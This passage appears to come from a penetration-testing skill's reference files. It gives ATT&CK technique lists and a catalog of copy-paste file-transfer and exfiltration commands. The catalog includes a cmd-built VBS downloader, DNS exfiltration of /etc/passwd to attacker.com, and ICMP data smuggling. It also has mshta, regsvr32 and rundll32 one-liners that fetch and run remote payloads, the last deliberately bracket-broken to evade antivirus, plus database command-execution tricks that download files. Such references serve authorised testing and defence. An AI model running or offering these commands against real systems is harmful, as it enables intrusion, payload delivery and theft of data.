# transferring-files (continued - part 2)

- [T1090](https://attack.mitre.org/techniques/T1090/) Proxy
- [T1105](https://attack.mitre.org/techniques/T1105/) Ingress Tool Transfer
- [T1132](https://attack.mitre.org/techniques/T1132/) Data Encoding — see also `analyzing-malware`, `analyzing-network-traffic`
- [T1572](https://attack.mitre.org/techniques/T1572/) Protocol Tunneling — see also `hunting-threats`

**Exfiltration** (TA0010)

- [T1041](https://attack.mitre.org/techniques/T1041/) Exfiltration Over C2 Channel
- [T1048](https://attack.mitre.org/techniques/T1048/) Exfiltration Over Alternative Protocol — see also `hunting-threats`, `analyzing-network-traffic`
- [T1567](https://attack.mitre.org/techniques/T1567/) Exfiltration Over Web Service — see also `hunting-threats`

Detection content for any of these: `engineering-detections`. Proactive search: `hunting-threats`. Post-compromise: `responding-to-incidents`.

<!-- attack:end -->

---

## Reference: `references/command-catalogs.md`

# File Transfer Command Catalogs

Exhaustive, copy-paste command references extracted from the file transfer
skill. The core methodology and decision guidance live in `../SKILL.md`; this
document holds the long per-tool / per-protocol command dumps.

## Contents

- [Windows cmd.exe VBS Downloader](#windows-cmdexe-vbs-downloader)
- [DNS Exfiltration](#dns-exfiltration)
- [ICMP Exfiltration](#icmp-exfiltration)
- [Living Off The Land (LOLBAS/GTFOBins)](#living-off-the-land-lolbasgtfobins)
- [Database Exfiltration](#database-exfiltration)
- [Encoding / Obfuscation](#encoding--obfuscation)

## Windows cmd.exe VBS Downloader

When no PowerShell, `certutil`, or `bitsadmin` is available, build a WinHTTP
downloader from `cmd.exe` and run it with `cscript`:

```cmd
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs

cscript wget.vbs http://10.10.10.10/file.exe file.exe
```

## DNS Exfiltration

```bash
# Encode data and send via DNS queries
for data in $(cat /etc/passwd | base64 | tr -d '=' | fold -w 32); do
  dig $data.attacker.com @dns-server
done

# Receive on DNS server logs
```

## ICMP Exfiltration

```bash
# Send data in ICMP packets
cat file.txt | xxd -p -c 16 | while read line; do
  ping -c 1 -p $line 10.10.10.10
done

# Receive with tcpdump
tcpdump -i eth0 icmp -X
```

## Living Off The Land (LOLBAS/GTFOBins)

**Windows LOLBAS:**
```cmd
# certutil (already shown)
certutil -urlcache -f http://10.10.10.10/file.exe file.exe

# mshta
mshta http://10.10.10.10/payload.hta

# regsvr32
regsvr32 /s /n /u /i:http://10.10.10.10/file.sct scrobj.dll

# rundll32 (squiblytwo)
rundll32.exe javascript:"\..\mshtml,RunHTML[A]pplication ";document.write();new%20ActiveXObject("WScript.Shell").Run("powershell -c I[E]X(New-Object Net.Web[C]lient).Download[S]tring('http://10.10.10.10/payload.ps1')")
```

> Bracket-broken (`RunHTML[A]pplication`, `I[E]X`, `Net.Web[C]lient`,
> `Download[S]tring`) — the intact one-liner is a stock AV signature. See
> "Antivirus false positives" in the repo README.

**Linux GTFOBins:**
```bash
# See GTFOBins for specific binaries
# https://gtfobins.github.io/
```

## Database Exfiltration

**MySQL:**
```sql
-- Write to file (requires FILE privilege)
SELECT * FROM users INTO OUTFILE '/tmp/users.txt';
SELECT LOAD_FILE('/etc/passwd') INTO OUTFILE '/tmp/passwd.txt';

-- Read from file
LOAD DATA INFILE '/tmp/data.txt' INTO TABLE users;
```

**MSSQL:**
```sql
-- Enable xp_cmdshell
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;

-- Use certutil to download
EXEC xp_cmdshell 'certutil -urlcache -f http://10.10.10.10/file.exe C:\Temp\file.exe';
```

**PostgreSQL:**
```sql
-- Write to file
COPY (SELECT * FROM users) TO '/tmp/users.txt';

-- Read from file
COPY users FROM '/tmp/data.txt';

-- Command execution to download
COPY (SELECT '') TO PROGRAM 'wget http://10.10.10.10/file.txt -O /tmp/file.txt';
```

## Encoding / Obfuscation

**Base64:**
```bash
# Encode
base64 file.txt > file.b64
cat file.txt | base64

# Decode
base64 -d file.b64 > file.txt
cat file.b64 | base64 -d > file.txt
```

**Hex Encoding:**
```bash
# Encode
xxd -p file.txt > file.hex
hexdump -ve '1/1 "%.2x"' file.txt > file.hex

# Decode
xxd -r -p file.hex > file.txt
```

**Gzip Compression:**
```bash
# Compress
gzip file.txt  # Creates file.txt.gz

# Decompress
gunzip file.txt.gz
```

**Tar Archive:**
```bash
# Create
tar -czf archive.tar.gz directory/

# Extract
tar -xzf archive.tar.gz
```
